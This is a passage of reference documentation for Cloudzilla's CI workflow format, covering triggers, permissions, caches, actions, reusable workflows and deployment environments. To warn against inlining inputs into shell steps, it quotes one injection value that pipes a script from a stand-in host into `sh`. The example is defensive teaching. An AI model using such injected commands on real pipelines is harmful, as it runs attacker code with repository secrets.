# CI workflows

A Workflow is a YAML file at `.cloudzilla/workflows/*.yml` or `*.yaml` in a Repository, in a documented subset of the
GitHub Actions syntax ([ADR 0004](./adr/0004-workflow-format-is-a-github-actions-subset.md)). The parser is
`internal/ci/workflow`: `Parse(path, data)` returns a validated `Workflow` with matrix jobs already expanded, or
line-numbered `Error`s. It is pure and knows nothing about the database.

## From a push to a result

A **Run** is one execution of one Workflow for one commit, numbered per Repository. It is created by:

- a push to a branch or tag whose `on.push` filters match, including the new tip a pull request merge leaves on its base
  branch. A push that only deletes refs creates none. The Run of an annotated tag is for the commit the tag points to;
- a pull request that is opened, reopened or has new commits (`opened`, `reopened`, `synchronize`), run for the head
  commit;
- a time in a Workflow's `on.schedule`, on the default branch ([Schedule](#schedule));
- a [merge queue](./merge-queue.md#ci) that built the commit a pull request would leave on its base branch
  (`merge_group`);
- **Run workflow** on the Actions tab, or `POST /api/v1/repos/{owner}/{repo}/actions/dispatch`, for a Workflow with
  `workflow_dispatch`. It takes the name of a branch or a tag only, whoever asks. A commit SHA and `refs/pull/<n>/head`
  are refused. The reason is that either may hold a fork's code, and the Run gets the repository's secrets with no
  approval. A branch named like one of them is refused too.

The Workflow file is read from the pushed commit and stored with the Run. A re-run at the same commit therefore uses the
same file even if the branch has moved on. A file that does not parse creates a Run that failed at once, with zero Jobs
and the parse message on its page. It posts one failing commit status named `ci/<file name without extension>`, so a
broken Workflow cannot be merged around.

A Run is `waiting`, `queued`, `running`, `success`, `failure` or `cancelled`. A `waiting` one is a pull request awaiting
approval, or a deployment held by its [environment](#environments). A Job also has `skipped`. Each Job posts a commit
status `ci/<job id>` (`ci/<job id> (<matrix values>)` for a matrix) linked to its Run. A required check in branch
protection therefore accepts built-in and external CI alike. A skipped Job reports `success`, a cancelled one `error`,
so a required check never passes by being cancelled. Two Workflows that use the same Job id on one commit share a
`ci/<job id>` status.

**Where results show.** The Actions tab lists Runs, with filters for workflow, branch, status and trigger. A Run page
shows the Job graph, the Steps and a running Job's log. It updates every 2 seconds until the Run finishes; an open
dialog and a comment being typed stay. A writer can cancel a Run, re-run all of it or only its failed and cancelled
Jobs, run a Workflow by hand, and approve a waiting fork Run. The pull request **Checks** tab groups each Run's Jobs and
keeps statuses that external CI posted in an **Other statuses** card. The pull request header, the commit list and the
file tree's last-commit row show a commit's combined state. `/{owner}/{repo}/checks` still resolves: it redirects to the
Actions tab, where **Commit statuses** lists what external CI posted.

**Switches.** `ci.enabled` (default on) hides the tab, the routes (including `/admin/runners` and its Admin nav tab) and
the schedulers when off, and creates no Runs. Settings, CI/CD has a per-repository toggle that stops new Runs and keeps
history. An archived repository creates no Runs, and re-running or approving one of its Runs is refused too (`ci_off`),
but its logs and artifacts stay readable. A private repository, and a soft-deleted one, answers a viewer who cannot read
it with the same 404 as a repository that does not exist.

**Who may do what.**

| Action                                                                 | Needs                                    |
| ---------------------------------------------------------------------- | ---------------------------------------- |
| View Runs, logs and artifacts                                          | `CanRead`                                |
| Run workflow, cancel, re-run, approve a fork Run                       | `CanWrite`                               |
| Repository secrets, repository runners, the CI/CD toggle, environments | `CanManage`                              |
| Decide on a deployment                                                 | a reviewer of the environment, signed in |
| Organization secrets and organization runners                          | org owner                                |
| Instance runners and the read-only CI limits at `/admin/runners`       | superadmin                               |

Scheduling limits (`ci.*`) are in [configuration](./configuration.md) (the `ci.*` rows). `/admin/runners` lists the five
scheduling limits read-only, with a link to that reference for changing one. Each has a plain label with its unit
(**Longest job, minutes** for `ci.max_job_minutes`) and the key beneath it. A new Run past `ci.max_queued_runs_per_repo`
cancels the repository's oldest `queued` Run, but never one of a [merge queue](./merge-queue.md#ci). A new push cancels
the older queued Runs of the same Workflow and ref. `concurrency` with `cancel-in-progress` also stops running ones in
the same group. Put `${{ github.ref }}` in the group when a merge queue runs the Workflow. Otherwise the Runs of its
entries cancel each other. A Job queued for more than 24 hours is cancelled as "no runner".

## Supported keys

| Level                                            | Keys                                                                                                                                                                                                                                                                                             |
| ------------------------------------------------ | ------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------ |
| Workflow                                         | `name`, `on`, `env`, `concurrency` (`group`, `cancel-in-progress`), `defaults` (`run`), `permissions`, `jobs`                                                                                                                                                                                    |
| `on`                                             | `push` (`branches`, `tags`, `paths`, `paths-ignore`), `pull_request` (`types`: `opened`, `reopened`, `synchronize`; `paths`, `paths-ignore`), `merge_group` (`types`: `checks_requested`), `schedule` (`cron`), `workflow_dispatch` (`inputs`), `workflow_call` (`inputs`, `secrets`, `outputs`) |
| Job                                              | `name`, `runs-on`, `needs`, `if`, `env`, `container` (image string), `timeout-minutes`, `strategy`, `defaults` (`run`), `permissions`, `services`, `cache`, `steps`, `outputs`, `artifacts`, `environment` (`name`, `url`)                                                                       |
| Job that calls a [Workflow](#reusable-workflows) | `name`, `uses`, `with`, `secrets`, `needs`, `if`, `strategy`, `permissions`                                                                                                                                                                                                                      |
| `defaults.run`                                   | `shell`, `working-directory`                                                                                                                                                                                                                                                                     |
| `services.<name>`                                | `image`, `env`, `credentials` (`username`, `password`), `options` (health flags)                                                                                                                                                                                                                 |
| `strategy`                                       | `matrix` (axes, `include`, `exclude`), `fail-fast`                                                                                                                                                                                                                                               |
| Step                                             | `id`, `name`, `run`, `env`, `if`, `timeout-minutes`, `working-directory`, `shell` (`sh` or `bash`)                                                                                                                                                                                               |
| Step that calls an [action](#actions)            | `id`, `name`, `uses`, `with`, `env`, `if`, `timeout-minutes`                                                                                                                                                                                                                                     |
| `artifacts` (a Cloudzilla extension)             | a list of `{name, path}` on the Job                                                                                                                                                                                                                                                              |
| `cache` (a Cloudzilla extension)                 | a list of `{key, path, restore-keys}` on the Job                                                                                                                                                                                                                                                 |

`on: push` alone, or a list of events, is accepted. `pull_request` defaults to all three types. `timeout-minutes`
defaults to 60 and may not pass 360.

`defaults.run` sets the `shell` and `working-directory` of Steps that don't name their own. The Step wins, then its Job,
then the Workflow, one key at a time:

```yaml
defaults:
  run:
    shell: bash
jobs:
  api:
    runs-on: linux
    defaults:
      run:
        working-directory: services/api
    steps:
      - run: go test ./...
```

`working-directory` is relative to the checkout and takes expressions, such as `${{ matrix.dir }}`. One that resolves to
a path outside the workspace fails the Step.

`branches` and `tags` take glob patterns:

- `*` matches within one path segment.
- `**` crosses `/`.
- `?` and `+` apply to the previous character.
- A leading `!` removes earlier matches.

A list needs one pattern without `!`. A list of patterns, or of a `choice` input's options, may hold up to 64 KiB. With
neither key, every branch and tag matches; with only one, the other kind of ref does not.

### Path filters

`paths` on `push` or `pull_request` starts the Workflow only when a changed file matches; `paths-ignore` starts it
unless every changed file matches. An event takes one of the two, not both: use `!` patterns in `paths` to include and
exclude. They take the same patterns as `branches`, and a `**/` also matches no directory at all, so `**/*.md` covers
`README.md`. A moved file counts under its old and its new path. A pattern is written from the repository root and
matches whole paths. A leading or trailing `/`, a `.` or `..` segment, and `[`, `]` or `\` fail the parse. The reason is
that a filter that never matches would pass every required check. Write `api/**` for a directory and `*` for a name with
brackets.

```yaml
on:
  pull_request:
    paths: ["api/**", "!api/docs/**"]
```

What counts as changed:

| Event                  | Compared                                                                        |
| ---------------------- | ------------------------------------------------------------------------------- |
| Push to a branch       | The old tip with the new tip, so a force-push works                             |
| First push of a branch | The merge base with the default branch with the new tip                         |
| Push of a tag          | Nothing: path filters are ignored                                               |
| `pull_request`         | The merge base with the base branch with the head: every file the Files tab has |
| `merge_group`          | Nothing: the event takes no path filters                                        |

The filter matches, and the Workflow runs, when nothing is known to have changed:

- no merge base
- an old tip that is gone
- an empty diff
- more than 3,000 changed files
- a [tree too large](./code-browser.md#large-trees) to compare
- patterns and paths too long to match in a few seconds

It also matches on a fork pull request whose files under `.cloudzilla/workflows/` or `.cloudzilla/actions/` differ from
the base branch's current ones. So neither an edited filter nor an outdated one lets a fork pass a required check
without the approval its Run waits for.

**Required checks.** A Workflow skipped by its path filter creates no Run. It posts `success`, "Skipped: no matching
paths", on each of its Jobs' `ci/<job id>` contexts, unless the commit already has a status there. GitHub posts nothing,
which leaves a required check pending forever. A `push` filter sees only that push: a docs-only push after a broken one
passes the check. Put the filter on `pull_request` when branch protection requires the check.

### Schedule

`schedule` takes up to 20 cron entries:

```yaml
on:
  schedule:
    - cron: "30 4 * * MON-FRI"
    - cron: "0 0 1 * *"
```

The five fields are minute, hour, day of month, month and day of week, in UTC. Each takes `*`, a value, a range (`1-5`),
a step (`*/15`, `1-30/5`, `20/15`) or a comma-separated list of those. Months and weekdays also take names, and Sunday
is 0 or 7. When both day fields are set, a day that matches either one counts; a field that starts with `*` is not set.
There are no `@daily` macros, and a day that never comes (30 February) fails the parse.

Only the default branch's Workflow files count, at its tip when the time comes. `workflow_schedules` caches them.
`SyncSchedules` rebuilds a repository's rows after a push, merge or pull mirror sync that moves the default branch, and
after the default branch changes. A file that does not parse has no schedule until it is fixed. An imported or forked
repository, or one whose file had `schedule` before the instance supported it, has none until its default branch next
moves.

`RunSchedules` polls every 30 seconds, so a Run starts up to half a minute late. A claim is a two-minute lease on the
row, taken with `SKIP LOCKED`. Even several instances therefore start only one Run per tick, and a tick whose instance
dies is taken up by another. A Run that fails to start is tried again every two minutes until it is an hour late. After
downtime a missed time runs once, however many were missed. Scheduled Runs of one Workflow start at least 5 minutes
apart: a time that comes sooner is skipped.

A scheduled Run has no user. `github.actor` is the owner, `github.event_name` is `schedule`, and a failure notifies only
users who watch the repository's failed Runs. It replaces an older scheduled Run of the same Workflow that is still
queued. Scheduled and push Runs never replace each other, unless they share a `concurrency` group with
`cancel-in-progress`. While CI is off for the repository, or the repository is archived, times pass without a Run. The
next one after it is back on runs. The same goes for a [pull mirror](./repo-mirrors.md), whose upstream could otherwise
run code here with the repository's secrets: its schedules start once mirroring stops. Cloudzilla never switches a
schedule off for inactivity.

### Inputs

`workflow_dispatch` can declare up to 25 typed inputs:

```yaml
on:
  workflow_dispatch:
    inputs:
      version:
        description: Version to release
        required: true
      target:
        type: choice
        options: [staging, production]
        default: staging
      dry_run:
        type: boolean
        default: true
```

`type` is `string` (the default), `boolean`, `choice`, `number` or `environment`. A name is letters, digits, `-` and
`_`, starting with a letter or `_`. A `choice` needs `options`, and a `default` must be a valid value of its type.

An `environment` input is a dropdown of the repository's [environments](#environments). It takes no `options`, and its
`default` is checked when the Run starts, because the file can't know which environments exist. The input is only a
value: the Job still has to say `environment: ${{ inputs.target }}`.

The values are checked against the Workflow file at the chosen ref before a Run exists. These are refused, with a
message per input: an unknown name, a required input with no value, a choice outside its options, and a number that does
not parse. An input that is not sent takes its default; one sent empty has no value. The Run keeps the resolved values,
so a re-run uses them again.

**Run workflow** draws a control per input of the chosen Workflow at the chosen ref. It shows a refused form again with
each message under its field. The Run page lists the values to everyone who can read the repository, so never pass a
secret as an input.

Expressions read them as `inputs.<name>`, on the server and the runner. A `boolean` is a real boolean, so
`if: inputs.dry_run` is false when it is unchecked, and a `number` is a number. In a Run started another way every input
is empty, and an input without a value is an empty string, `false` for a boolean. `github.event.inputs` fails the parse.

An input inlined into `run:` becomes part of the script, so whoever starts the Run can inject shell code. Pass it
through `env:`:

```yaml
steps:
  # Wrong: a version of `1; curl evil.example | sh` runs.
  - run: ./release.sh ${{ inputs.version }}
  # Right: the script sees a variable and its text never changes.
  - run: ./release.sh "$VERSION"
    env:
      VERSION: ${{ inputs.version }}
```

## Expressions

`${{ }}` is accepted in string values and `if:` takes an expression with or without it.

- Contexts: `github` (`sha`, `ref`, `ref_name`, `event_name`, `actor`, `repository`, `run_number`, `server_url`,
  `token`), `env`, `secrets`, `matrix`, `needs.<id>.result`, `needs.<id>.outputs.<name>`, `steps.<id>.outputs.<name>`,
  `inputs`.
- Functions: `success()`, `failure()`, `always()`, `cancelled()`, `contains`, `startsWith`, `endsWith`, `format`, and
  `hashFiles` in a [cache](#dependency-cache).
- Operators: `==`, `!=`, `&&`, `||`, `!` and parentheses. String comparison ignores case.
- An `if:` with no status function is treated as `success() && (…)`; with no `if:`, as `success()`.
- `secrets.*` and `github.token` are checked at parse time and left in the string for the runner. The server never
  resolves them, so a Job's `if:` cannot read them. In `working-directory`, which is not masked, they fail the parse.
- `env.<name>` gives the resolved value. The Workflow's and the Job's `env` are one mapping, where the Job's value wins,
  and a Step's is a second one. A value reads those of its own mapping that don't read `env` themselves, and a Step's
  value reads the whole first mapping too. A Job's `if:` runs on the server and sees `env` as the file has it, with any
  `${{ }}` in it unresolved.
- One expression or string may resolve to at most 4 MiB, and so may all the `env` of a Step.

An unknown context, function or operator fails the parse.

### fail-fast

`strategy.fail-fast` defaults to true. When one Job of a matrix fails, the Jobs of that matrix that have not started are
`skipped` ("fail-fast: <Job> failed"). One that is running is `cancelled`, so its runner stops at the next heartbeat.
Other Jobs of the Run are left alone, and a Job that needs the matrix sees a failed result either way. With
`fail-fast: false` every combination runs to its end. A failed-only re-run runs the Jobs fail-fast skipped as well as
the failed one.

## The Workflow token

A Step can call the Cloudzilla API, push a tag or upload a package without a personal access token. Each Job gets a
**Workflow token** (`czw_…`), minted when a runner claims the Job and dead the moment the Job leaves `running`. A Step
reads it as `${{ github.token }}`, or as `${{ secrets.GITHUB_TOKEN }}` unless a stored secret has that name. It is in no
Step's environment until the workflow puts it there:

```yaml
permissions:
  contents: read
  pull-requests: write
jobs:
  comment:
    runs-on: linux
    steps:
      - run: |
          curl -fsS -H "Authorization: Bearer $TOKEN" -H "Content-Type: application/json" -d '{"body":"Preview is up"}' \
            "$GITHUB_SERVER_URL/api/v1/repos/$GITHUB_REPOSITORY/pulls/12/comments"
        env:
          TOKEN: ${{ github.token }}
```

Git over HTTP takes it as the Basic password with any username. `GITHUB_SERVER_URL` and `github.server_url` hold the
Instance's address.

**Who it acts as.** The built-in user `cloudzilla-actions`, never the person who started the Run. It has no
administrator's bypass, and branch protection and [push rules](./repo-rules.md) apply to it in full. Where a tag rule
restricts who may create a tag, the token may only if the rule lets Workflows. It never moves or deletes a protected
tag. It reaches the Job's own repository only. Whatever its permissions, it may never do the following
([access control](./access-control.md#workflow-token)):

- approve a pull request
- change or merge a change to files under `.cloudzilla/workflows/` and `.cloudzilla/actions/` or to an `action.yml`
- turn on auto-merge
- use a route that no permission names

**No loops.** A push or tag made with it, or a pull request it opens or reopens, starts no Runs. `workflow_dispatch`
does.

### `permissions`

The key goes on the Workflow or on a Job, whose own key replaces the Workflow's. It is a mapping of names to `read`,
`write` or `none`, or one of `read-all`, `write-all` and `{}`. `write` includes `read`, and once the key is there every
name left out is `none`. **Without the key the token has `contents: read` and `packages: read`.**

| Name            | `read`                                            | `write` adds                                       |
| --------------- | ------------------------------------------------- | -------------------------------------------------- |
| `contents`      | git fetch, commits, branches, tags, releases, LFS | git push, branches, tags, releases and assets, LFS |
| `issues`        | issues, comments, labels, milestones              | the same, for writing                              |
| `pull-requests` | pull requests, comments, reviews, stacks          | opening, editing, commenting, requesting reviewers |
| `statuses`      | commit statuses                                   | posting one                                        |
| `actions`       | Runs, logs and artifact lists                     | dispatch, cancel, re-run other than a fork's Run   |
| `packages`      | downloading generic files                         | uploading and deleting them, not container images  |

Merging, updating a branch and anything else that moves a branch through a pull request needs `contents: write` and
`pull-requests: write`. GitHub's other names (`checks`, `id-token`, `deployments` and so on) fail the parse as not
supported. A fork pull request's Run never gets more than `read`, whatever its Workflow says. A repository's
[contribution levels](./contributions.md#levels) don't stop a token that may write.

The set is worked out when the Run is created, kept with the Job, and worked out again for a re-run. The Job's log opens
with it, under **Set up job**. The runner masks the token in the log, and the server masks anything of its shape again.

## Services

`services` starts containers next to the Job, such as a database for its tests:

```yaml
jobs:
  test:
    runs-on: linux
    services:
      postgres:
        image: postgres:18
        env:
          POSTGRES_PASSWORD: ${{ secrets.TEST_DB_PASSWORD }}
        options: >-
          --health-cmd "pg_isready -U postgres" --health-interval 2s --health-retries 20
    steps:
      - run: go test ./...
        env:
          DATABASE_URL: postgres://postgres:${{ secrets.TEST_DB_PASSWORD }}@postgres:5432/postgres
```

- **Address.** Steps reach a service at its name and the port it listens on: `postgres:5432`. Ports are not mapped to
  `localhost` as on GitHub, so `ports` fails the parse. A name is letters, digits, `-` and `_`, up to 63 characters, and
  a Job may have 5 services.
- **Readiness.** Services start before the checkout. The first Step waits until each service with a health check, from
  `options` or from its image, is healthy, for at most 5 minutes. One without a health check counts as ready as soon as
  it runs, so give a database one.
- **`options`** takes `--health-cmd`, `--health-interval`, `--health-timeout`, `--health-retries` and
  `--health-start-period`. Any other flag fails the parse.
- **Expressions** work in `env` and `credentials`, not in `image` or `options`. A value in `env` cannot hold a line
  break. `image` must pass the runner's `allowed_images`, like a Job's `container`.
- **Private images.** `credentials` logs in for that one pull and leaves nothing in the runner host's Docker config. The
  image is removed after the Job, unless the host already had it. A fork Run gets no secrets, so its credentials are
  empty and the Job fails with a message that says so.
- **Output.** A service that stops or stays unhealthy fails the Job, with its last 50 lines in the Job's log. When a
  Step fails, the log gets the last 100 lines of every service, under **Job output**. Secrets are masked in both.
- **Limits.** A service is held to the Job container's limits: uid 1000, no capabilities, no host mounts. The official
  `postgres`, `redis`, `mysql` and `rabbitmq` images start that way. One that insists on root, such as `mongo:8`, needs
  a runner started with `--service-user=image` ([Services on the runner](#services-on-the-runner)).

`volumes` and `command` are not supported.

## Dependency cache

`cache` keeps directories between Runs, such as downloaded dependencies:

```yaml
jobs:
  test:
    runs-on: linux
    cache:
      - key: go-${{ hashFiles('go.sum') }}
        path: ~/go/pkg/mod
        restore-keys: go-
    steps:
      - run: go test ./...
```

`cache:` is a Cloudzilla extension: on GitHub this is the `actions/cache` action, whose names it borrows. A Job may have
5 entries. `path` and `restore-keys` take a string, a string of several lines or a list.

- **`key`** names the cache. `hashFiles('pattern', …)` is the hash of the files in the checkout that match, so the key
  changes when they do. It takes the patterns of [path filters](#path-filters) and works only in `key` and
  `restore-keys`, with at most 100 patterns in a call. With no match it is empty, and the log says so. A key is one line
  of at most 512 bytes.
- **`path`** is relative to the checkout, or below the Job's home with `~/`. It may not leave them, and patterns are
  refused. The tool has to keep its files there: the official `golang` images don't use the home, so set
  `GOMODCACHE: /workspace/home/go/pkg/mod` in `env`.
- **Restore** runs after the checkout and before the first Step. The exact key wins. Otherwise each of `restore-keys`,
  at most 10, matches the start of a key, newest first.
- **Save** runs after the Steps, only if the Job passed and the exact key was not restored. A saved cache never changes,
  so a key needs something that changes with its content.
- **A cache problem never fails a Job.** Every hit, miss, save and error is a line in the Job's log. The image needs
  `tar`.

A cache from an arm64 runner is a miss on an amd64 one, and so is one saved with other paths.

**Who sees which cache:**

| Run                                 | Saves to           | Restores from                                                                   |
| ----------------------------------- | ------------------ | ------------------------------------------------------------------------------- |
| Push or dispatch on a branch or tag | that ref           | that ref, then the default branch                                               |
| Schedule                            | the default branch | the default branch                                                              |
| Pull request of the same repository | the pull request   | the pull request, its base, the default branch                                  |
| Fork pull request, approved or not  | nothing            | nothing                                                                         |
| [Merge queue](./merge-queue.md#ci)  | nothing            | the base branch of the queue, the default branch; nothing with a fork's changes |

A [private branch](#private-branches)'s caches stay with its invite list: a branch that takes the name later has its
own.

So a branch cannot put files into a build of the default branch. A cache is not a place for secrets: **every Job of a
branch or pull request in the repository can read the default branch's caches.** Never list a directory that a login
writes to, such as `~/.docker`. `secrets.*` and `github.token` fail the parse in a cache, because its key is shown in
the settings. A cache whose key or path gets a secret from `env` or an output is skipped. With a secret as short as a
common word, any `env` or output value that contains the word counts.

One cache may be 1 GiB compressed (`ci.max_cache_bytes`) and a repository's caches 5 GiB together
(`ci.max_cache_bytes_per_repo`), past which the least recently used go first. One that nobody restores for 7 days is
deleted (`ci.cache_retention`). Settings, CI/CD lists the caches and deletes them.

## Outputs

A Job passes values to the Jobs that need it through `outputs`:

```yaml
jobs:
  build:
    runs-on: linux
    outputs:
      version: ${{ steps.version.outputs.version }}
    steps:
      - id: version
        run: echo "version=$(cat VERSION)" >> "$GITHUB_OUTPUT"
  release:
    needs: build
    if: needs.build.outputs.version != ''
    runs-on: linux
    steps:
      - run: ./release.sh "$VERSION"
        env:
          VERSION: ${{ needs.build.outputs.version }}
```

- **Writing.** Each Step has its own file at `$GITHUB_OUTPUT`. It takes `name=value` lines, and `name<<EOF`, the lines
  of the value and `EOF` for a value with line breaks. The Step needs an `id` for its outputs to be read. A file that
  does not follow the form fails the Step.
- **Reading.** Later Steps of the Job, its `outputs` and its artifact names read `steps.<id>.outputs.<name>`. A Job that
  lists the other in `needs` reads `needs.<id>.outputs.<name>` in its `if`, `env`, Steps, `outputs`, `services`, `cache`
  and artifact names. Its `name`, `runs-on`, `container` and artifact paths take no output. A Step that comes later or
  does not exist, a Job missing from `needs` and an output nobody declared fail the parse with the line. On GitHub each
  gives an empty string.
- **When.** `outputs` are worked out after the last Step, also when the Job failed. A cancelled or lost Job has none. A
  re-run of failed Jobs reads the outputs of the attempt that passed.
- **Matrix.** The Jobs of a matrix share one set. The last to finish wins, and an empty value never replaces a set one.
- **Secrets.** An output that holds a secret or the Workflow token is left out, with a line in the Job's log. The server
  checks again before it stores the outputs.
- **Size.** 1 MiB for all the outputs of a Job's Steps, and for the Job's own. More fails the Job. A Job whose `needs`
  have more than 8 MiB between them fails as well. So does one whose `if` is still waiting once the `if`s that ran with
  it have compared 64 MiB of text. Linux refuses to start a program with one variable over 128 KiB, so keep outputs
  small.

An output can carry text that someone else wrote, such as a branch name or a pull request's title. Inlined into `run:`
it becomes part of the script, so pass it through `env:`, as with [inputs](#inputs).

## Actions

An **action** is a list of shell Steps kept in one place and used from many Workflows. A Step names it with `uses` and
passes it inputs with `with`:

```yaml
jobs:
  test:
    runs-on: linux
    steps:
      - name: Set up the tool
        id: tool
        uses: ./.cloudzilla/actions/setup
        with:
          version: "1.4"
      - run: tool --version
      - uses: https://github.com/snok/install-poetry@bdb50f481b9c2e68b653d9969d71121c38e87601
```

The first one is `.cloudzilla/actions/setup/action.yml` in the same repository:

```yaml
name: Set up the tool
inputs:
  version:
    description: Version to install
    required: true
outputs:
  path:
    value: ${{ steps.install.outputs.path }}
runs:
  using: composite
  steps:
    - id: install
      shell: sh
      run: |
        "$GITHUB_ACTION_PATH/install.sh" "$VERSION"
        echo "$HOME/tool/bin" >> "$GITHUB_PATH"
        echo "path=$HOME/tool/bin" >> "$GITHUB_OUTPUT"
      env:
        VERSION: ${{ inputs.version }}
```

- **Only composite actions run.** `using: node20`, `using: docker` and `docker://` fail with a message that says so.
- **The calling Step** takes `id`, `name`, `uses`, `with`, `env`, `if` and `timeout-minutes`, which covers the whole
  call. `run`, `shell` and `working-directory` beside `uses` fail the parse. When its `if` is false, no Step of the
  action runs.
- **An `action.yml`** takes `name`, `description`, `author`, `branding`, `inputs` (`description`, `required`,
  `default`), `outputs` (`description`, `value`) and `runs` (`using`, `steps`). An inner Step takes `id`, `name`, `run`,
  `shell` (required with `run`), `env`, `if`, `working-directory`, `uses` and `with`.
- **Inputs** are strings. One that the action does not declare, and a required one left out, fail the Run before it
  starts.
- **Inside**, expressions read `inputs`, `steps` (the action's own), `github` without `token`, and `env`. `secrets`,
  `github.token`, `matrix`, `needs` and `hashFiles` fail the parse: the caller passes what the action needs in `with` or
  `env`.
- **Files.** The whole source is at `$GITHUB_ACTION_PATH` (also `github.action_path`), so an action can bring scripts.
  `working-directory` stays relative to the checkout.
- **Outputs** are read as `steps.<id of the calling Step>.outputs.<name>`.
- **`GITHUB_PATH`.** A Step, in an action or not, can add a directory to `PATH` for the later Steps of the Job. It
  writes the directory's absolute path as a line of the file at `$GITHUB_PATH`. A relative path or one with a `:` fails
  the Step.

On the Run page the Steps of an action carry its name ("Set up the tool › install"). The **Actions and workflows** card
lists every source with its commit.

### Where they come from

| `uses:`                                        | Names                                                                  |
| ---------------------------------------------- | ---------------------------------------------------------------------- |
| `./.cloudzilla/actions/<name>`                 | An action of the same repository and commit                            |
| `./.cloudzilla/workflows/<file>`               | A Workflow of the same repository and commit, on a Job                 |
| `owner/repo@ref`, `owner/repo/<dir>@ref`       | An action in a repository **on this Instance**                         |
| `owner/repo/.cloudzilla/workflows/<file>@ref`  | A Workflow in a repository on this Instance, on a Job                  |
| `https://host/org/repo[/<dir>]@<sha>`          | An action from another host                                            |
| `https://host/org/repo/<dir>/<file>.yml@<sha>` | A Workflow from one, in `.cloudzilla/workflows` or `.github/workflows` |

`actions/checkout@v4` therefore means a repository `actions/checkout` here, not on github.com. The value is a literal:
an expression in `uses` fails the parse. In a file that came from another host, a bare name means that host and `./`
means that file's own repository and commit.

**Pinning.** A source of the same owner as the Run's repository may be named by branch, tag or full commit SHA. Every
other source, here or outside, takes the **full 40-character SHA**, at every level of nesting. A tag can be moved to
other code that then runs with your secrets; a commit cannot. The SHA has to be reachable from a branch or tag of the
repository it names. The reason is that a host also serves the commits of forks under the parent's name.

A Job with an [environment](#environments) needs more: `./` or a full SHA for all of its actions and for every Workflow
that leads to it. Sources of the same owner are included. The environment checks the Run's branch, so without this a
moved tag in a sibling repository could read its secrets.

**From another host.** The operator lists what may be named in `ci.allowed_action_sources` (`host/org/repo`,
`host/org/*` or `host/*`). The list is **empty by default**, so nothing outside runs until someone allows it. Only
public repositories over HTTPS work, on a public address and without redirects. The server fetches a source once and
keeps the copy ([storage](./storage.md#outside-actions)); runners get it from the server and need no access to that
host. While a fetch runs, the Run is `queued` and its page says "Fetching actions".

A [private branch](./private-branches.md) of any repository, and a commit only it holds, can't be used, not even by a
Run of that branch. Whoever sees a Run sees what it names.

**Private repositories on this Instance** can be used when all of these hold; otherwise the message is that of a
repository that does not exist:

- the source and the calling repository have the same owner, and the calling repository is private too;
- an administrator of the source turned on **Share actions and workflows** under Settings, CI/CD;
- for a fork's Run, the pull request's author can read the source.

A log shows the scripts an action runs. If the calling repository is made public later, its old logs show them to
everyone.

A re-run uses the commits of the first attempt, also after a branch or tag moved. Access is checked again. When a source
was removed from the allowlist, deleted or no longer shared, the re-run or the Job fails with the reason.

### What an action can reach

**An action can reach everything its Job is given.** Its Steps run in the same container and as the same user as yours.
They can read the checkout and change files that later Steps run. They can also leave a process behind that reads the
environment of the next Step, secrets included. That an action cannot name `secrets` prevents accidents. It does not
contain a hostile action.

So read an action before you pin it. Run one you do not trust in a Job of its own without secrets and with
`permissions: {}`. A [reusable Workflow](#reusable-workflows) is a real boundary: it runs in Jobs of its own, and the
server sends them only the secrets you map.

## Reusable Workflows

A Workflow with `on.workflow_call` can be called from a Job of another one. This is `.cloudzilla/workflows/release.yml`
in `acme/ci`:

```yaml
on:
  workflow_call:
    inputs:
      channel:
        type: string
        default: beta
    secrets:
      deploy-key:
        required: true
    outputs:
      version:
        value: ${{ jobs.publish.outputs.version }}
jobs:
  publish:
    runs-on: linux
    outputs:
      version: ${{ steps.release.outputs.version }}
    steps:
      - id: release
        run: ./release.sh "$CHANNEL"
        env:
          CHANNEL: ${{ inputs.channel }}
          DEPLOY_KEY: ${{ secrets.deploy-key }}
```

And this calls it:

```yaml
jobs:
  release:
    uses: acme/ci/.cloudzilla/workflows/release.yml@v2
    permissions:
      contents: read
    with:
      channel: stable
    secrets:
      deploy-key: ${{ secrets.PROD_DEPLOY_KEY }}
  announce:
    needs: release
    runs-on: linux
    steps:
      - run: echo "Released $VERSION"
        env:
          VERSION: ${{ needs.release.outputs.version }}
```

- **The calling Job** takes `name`, `uses`, `with`, `secrets`, `needs`, `if`, `strategy` and `permissions`. It runs
  nothing itself: its result is that of the called Jobs together, and `needs`, `fail-fast` and re-runs treat it as one
  Job.
- **`with`** reads `github` (without `token`), `inputs`, `matrix` and `needs`, and is checked against the declared
  `inputs` (`type` is `string`, `boolean` or `number`). `secrets` in `with` fails the parse.
- **Context.** `github`, the checkout and the Workflow token are the caller's. The called file's own `env` and
  `defaults` apply, the caller's do not. `concurrency` in a called file fails the Run.
- **Secrets.** The called Jobs get only the secrets mapped under `secrets:`, each as exactly `${{ secrets.NAME }}`.
  `secrets: inherit` passes all of them and works only for a Workflow of the same owner. A name that the called file
  reads but neither declares nor inherits fails the Run.
- **Permissions.** The calling Job's [permissions](#permissions) are the most the called Jobs can have. A called file
  that asks for more fails the Run before anything starts and names the permission.
- **Environments.** Only a Workflow of the same owner may name an `environment`. It is the caller's, with its rules, and
  a called Job that passed them gets its secrets without a mapping. A secret of that name which the caller did not map
  is not used in its place.
- **Caches.** A Workflow of another owner has caches of its own in the calling repository, so it can neither read nor
  plant one of yours.
- **Statuses** are `ci/<calling job> / <called job>`. A required check on a called Workflow names each of its Jobs. A
  calling Job reports only a failure of its own, such as a source that is no longer allowed.

## Environments

An **environment** is a place a Job deploys to, such as `production`, with its own secrets and rules. An administrator
creates one under Settings, CI/CD (at most 50 per repository), and a Job names it:

```yaml
jobs:
  deploy:
    runs-on: linux
    needs: build
    environment:
      name: production
      url: https://app.example.com/${{ steps.release.outputs.version }}
    steps:
      - id: release
        run: ./deploy.sh
        env:
          DEPLOY_KEY: ${{ secrets.DEPLOY_KEY }}
```

`environment: production` is the short form. The name takes expressions over `github`, `inputs`, `matrix` and `needs`,
which the server knows. `env`, `secrets` and `steps` fail the parse. Names ignore case. A name that is empty or that no
environment has **fails the Job**. Cloudzilla never creates an environment from a Workflow file, so a typo can't deploy
without the rules.

`url` is where the deployment answers. The runner resolves it after the Steps, so it can use their outputs. It must
start with `http://` or `https://` and be at most 2 KiB. One that doesn't, or that holds a secret, is left out with a
line in the log, and the Job still succeeds. A Job with a `url` needs a `cz-runner` that speaks protocol 2. An older one
runs every other Job with an environment.

### Rules

A Job reaches its environment once its `needs` are finished and its `if` is true. Then, in this order:

1. **A Run without secrets is refused,** such as a fork's. The Job fails with "a run without secrets can't deploy", even
   after the Run was approved.
